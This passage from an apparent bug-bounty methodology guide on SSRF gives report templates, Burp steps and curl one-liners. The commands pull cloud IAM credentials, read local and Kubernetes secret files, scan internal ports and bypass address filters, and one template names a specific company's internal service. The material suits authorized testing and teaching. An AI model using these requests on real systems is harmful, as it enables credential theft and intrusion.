  -H "Authorization: Bearer [valid_token]"
```

```markdown
2. Observe the response:
[Paste response showing IAM role name]

3. Use the role name to retrieve credentials:
```

```bash
curl -s "https://api.target.com/endpoint?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME" \
  -H "Authorization: Bearer [valid_token]"
```

```markdown
4. Observe the response:
[Paste response showing AccessKeyId, SecretAccessKey, Token]

**Impact:** An attacker can retrieve AWS credentials for the [ROLE-NAME]
IAM role, which has the following permissions: [describe permissions].
This allows [specific actions the attacker can now take].
```

---

### Template 2: Blind SSRF PoC

```markdown
**Title:** Blind SSRF via [parameter] — Server makes outbound requests
to attacker-controlled hosts

**Severity:** Medium (escalates to High/Critical if internal access confirmed)

**Steps to reproduce:**

1. Set up an OOB listener at https://YOUR-ID.interact.sh/

2. Send the following request:
```

```bash
curl -s -X POST "https://api.target.com/webhook-settings" \
  -H "Authorization: Bearer [valid_token]" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url": "https://YOUR-ID.interact.sh/ssrf-test-001"}'
```

```markdown
3. Trigger the webhook by performing [action]:
[curl or steps to trigger the server to call the webhook]

4. Observe interaction in OOB server:
[Screenshot of OOB server showing incoming request]
[Include: source IP, User-Agent, timestamp, request path]

5. Confirm source IP matches target server:
```

```bash
dig +short api.target.com
# Compare with OOB source IP
```

```markdown
**OOB Evidence:**
Source IP:   [IP address — confirm it belongs to target's infrastructure]
User-Agent:  [Reveals internal HTTP client used]
Timestamp:   [Confirms server made the request]
Request URL: /ssrf-test-001 (our canary path)

**Why this matters:** The server can make requests to internal network
addresses using the same mechanism. Testing with http://169.254.169.254/
demonstrates the escalation path.
```

---

### Template 3: SSRF + Internal Topology PoC

```markdown
**Title:** SSRF Enables Targeted Access to Internal Authentication
Service via Disclosed Kubernetes Cluster Topology

**Severity:** Critical

**Pre-condition:** Service topology disclosure finding confirmed
[service-name].[namespace].svc.cluster.local as the internal address
of [service description].

**Steps to reproduce:**

1. Use the disclosed internal service address as the SSRF target:
```

```bash
curl -s "https://api.target.com/fetch?url=http://sheriff-server.sheriff.svc.cluster.local/oauth2/token/" \
  -H "Authorization: Bearer [valid_token]"
```

```markdown
2. Observe the response:
[Response from internal service — no external authentication required]

**Why this is Critical:** Without the topology disclosure, an attacker
must brute-force internal addresses. With the disclosed Kubernetes DNS
names, the authentication service is reached directly. The same service
handles all authentication for [describe scope]. Access without
authentication could allow [specific impact].
```

---

## 15. Burp Suite Steps

### Setting Up SSRF Testing in Burp

```
1. Proxy → Intercept → turn ON
2. Browse to the feature that loads external content
3. Intercept the request containing the URL parameter
4. Send to Repeater
5. In Repeater, modify the URL parameter
```

### Using Burp Collaborator for Blind SSRF

```
1. Burp menu → Burp Collaborator client (Pro only)
2. Click "Copy to clipboard" to get your unique domain
3. In Repeater, paste the Collaborator domain as the URL value:
   url=http://YOUR-ID.oastify.com/test
4. Send the request
5. In the Collaborator client, click "Poll now"
6. Look for DNS or HTTP interactions — these confirm blind SSRF
```

### Using Intruder for Internal Port Scanning

```
1. Send the SSRF request to Intruder
2. Mark the port number as the payload position:
   url=http://127.0.0.1:§80§/
3. Payload type: Numbers
4. From: 1, To: 65535, Step: 1
5. Start attack
6. Sort results by Response length or Status code
7. Different-length responses indicate open ports
```

### Using the Site Map to Find SSRF Endpoints

```
1. Browse the entire application with Intercept OFF
2. Target → Site map → right-click target domain → Spider this host
3. In Site map, filter by "Form parameters"
4. Look for parameters with names matching:
   url, uri, link, src, dest, redirect, callback, webhook, endpoint
5. Send any containing URL-like values to Repeater for testing
```

---

## 16. Tools and Commands

### Complete Tool List

```bash
# Arjun — hidden parameter discovery
pip3 install arjun --break-system-packages
arjun -u "https://api.target.com/endpoint/" -m POST -t 10

# ffuf — content and parameter fuzzing
apt-get install ffuf
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://api.target.com/endpoint/?FUZZ=http://169.254.169.254/" \
  -mc 200,302,500 -fs [baseline_size]

# interactsh — OOB server (free Collaborator alternative)
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
interactsh-client

# httpx — live host confirmation
echo "169.254.169.254" | httpx -silent

# nuclei — automated SSRF template scanning
nuclei -t ssrf/ -u https://api.target.com/
```

### curl One-Liners

```bash
# Test all localhost representations
for addr in "localhost" "127.0.0.1" "0x7f000001" "2130706433" \
            "0177.0.0.01" "[::1]" "127.1"; do
  echo -n "$addr: "
  curl -s "https://api.target.com/fetch?url=http://$addr/" \
    -w "HTTP %{http_code} | %{time_total}s\n" -o /dev/null
done

# Test all metadata endpoints
for endpoint in \
  "http://169.254.169.254/" \
  "http://169.254.169.254/latest/meta-data/" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  "http://metadata.google.internal/computeMetadata/v1/" \
  "http://169.254.169.254/metadata/instance"; do
  echo -n "$endpoint: "
  curl -s "https://api.target.com/fetch?url=$endpoint" \
    -w "HTTP %{http_code} | Size: %{size_download} bytes\n" -o /dev/null
done

# Test file:// protocol
for path in "/etc/passwd" "/etc/hosts" "/proc/self/environ" \
            "/var/run/secrets/kubernetes.io/serviceaccount/token"; do
  echo "=== file://$path ==="
  curl -s "https://api.target.com/fetch?url=file://$path" | head -3
done
```

---

## 17. Reporting Guide

### SSRF Severity Assessment

| Condition | Severity | Reasoning |
|---|---|---|
| Cloud metadata accessible + credentials retrieved | Critical | IAM credentials = AWS/GCP account access |
| Internal admin panel bypassed without auth | Critical | Full admin access without authentication |
| Internal services accessible (auth required) | High | Attack surface expansion, potential escalation |
| Kubernetes API accessible | Critical | Potential cluster takeover |
| Blind SSRF confirmed (OOB only) | Medium | Confirmed outbound requests, escalation potential |
| Internal port scan possible | Medium | Network mapping, staging for deeper attack |
| SSRF + disclosed internal addresses | High → Critical | Targeted access, no guessing required |

### What Every SSRF Report Needs

```
1. Vulnerable endpoint and parameter:
   POST /api/import?source=[HERE]

2. Exact proof-of-concept request:
   Complete curl command — copy-pasteable

3. Exact response demonstrating impact:
   The internal data returned, or OOB evidence

4. Source IP confirmation:
   Prove the request came from the target's server

5. Impact statement:
   What can an attacker do with this? Be specific.
   "Retrieve AWS IAM credentials allowing S3 read access to all buckets"
   Not: "Access internal services"

6. Escalation path:
   What is the worst-case chain from this SSRF?
```

---

## 18. Common Pitfalls and Anti-Patterns

### Pitfall 1: Stopping at OOB Confirmation

Getting a DNS ping in your OOB server confirms the server makes
outbound requests. This is Medium severity at best. Always push to
escalate: try localhost, try metadata, try internal services.

### Pitfall 2: Not Saving the Source IP

The source IP in your OOB server request is evidence that the
request came from the target's infrastructure. Screenshot it
immediately. It is often needed to confirm the finding is not
from your own IP.

### Pitfall 3: Confusing SSRF with Open Redirect

Open redirect: the server sends a 302 to the client, client follows
SSRF: the server itself fetches the URL and processes the response

Test the difference:
```bash
# Open redirect: your browser follows the redirect
curl -sI "https://api.target.com/redirect?to=http://evil.com" | grep "location:"
# → location: http://evil.com

# SSRF: the SERVER fetches the URL and returns content to you
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/"
# → [content from 169.254.169.254 returned in response]
```

### Pitfall 4: Ignoring Protocol Options

Testing only `http://` misses `file://`, `gopher://`, `dict://`.
Each protocol has different capabilities. `file://` reads local
files. `gopher://` crafts arbitrary TCP payloads.

### Pitfall 5: Not Checking for Response Differences

When testing internal port scanning via blind SSRF, you need a
baseline for a closed port to compare against an open port. Without
the baseline, you cannot interpret the timing differences.

### Pitfall 6: Forgetting Redirect Following

Many SSRF filters check the initial URL but forget that the server
may follow redirects. Test with a redirect server that points to
blocked internal addresses.

---

## Quick Reference — SSRF Test Checklist

```
Before testing:
□ Identify all URL-accepting parameters in scope
□ Set up OOB server (Collaborator, interactsh, or webhook.site)
□ Note the parameter encoding format (URL-encoded? JSON? form?)

Basic tests:
□ External OOB domain → confirm server makes outbound requests
□ http://localhost/ → confirm loopback access
□ http://127.0.0.1/ → confirm loopback access
□ http://169.254.169.254/ → confirm cloud metadata access

Escalation tests:
□ /latest/meta-data/iam/security-credentials/ → IAM role name
□ /latest/meta-data/iam/security-credentials/ROLE → credentials
□ Internal port scan (common ports on discovered hosts)
□ Kubernetes API server (kubernetes.default.svc)
□ file:///etc/passwd → local file read
□ file:///var/run/secrets/kubernetes.io/serviceaccount/token

If blocked:
□ Try IP obfuscation (hex, decimal, octal)
□ Try DNS aliases (nip.io, localtest.me)
□ Try protocol variations (uppercase HTTP, IPv6)
□ Try open redirect chain
□ Try Gopher protocol for non-HTTP services

For chaining:
□ Check topology disclosure findings for internal addresses
□ Use disclosed Kubernetes service names as targets
□ Chain with open redirects to bypass allowlists
□ Target HTTP Smuggling to reach internal services without explicit SSRF
```

---

*Built from Robinhood bug bounty engagement research, June 2026*
*PortSwigger Web Security Academy SSRF module (Rana Khalil methodology)*
*Key reference: Kubernetes topology + HTTP Request Smuggling chain*
